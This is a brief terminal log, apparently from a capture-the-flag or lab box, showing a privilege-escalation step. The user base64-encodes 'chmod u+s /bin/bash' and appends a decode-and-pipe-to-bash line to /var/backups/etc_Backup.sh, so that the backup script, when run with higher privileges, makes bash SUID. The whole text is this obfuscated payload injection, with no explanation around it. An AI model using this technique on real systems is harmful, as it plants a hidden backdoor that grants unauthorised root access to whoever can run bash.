snort@ochima:~/etc$ echo -n "chmod u+s /bin/bash" | base64
echo -n "chmod u+s /bin/bash" | base64                                                               
Y2htb2QgdStzIC9iaW4vYmFzaA==                                                                         
snort@ochima:~/etc$ echo "echo -n 'Y2htb2QgdStzIC9iaW4vYmFzaA=='|base64 -d|bash" >> /var/backups/etc_Backup.sh


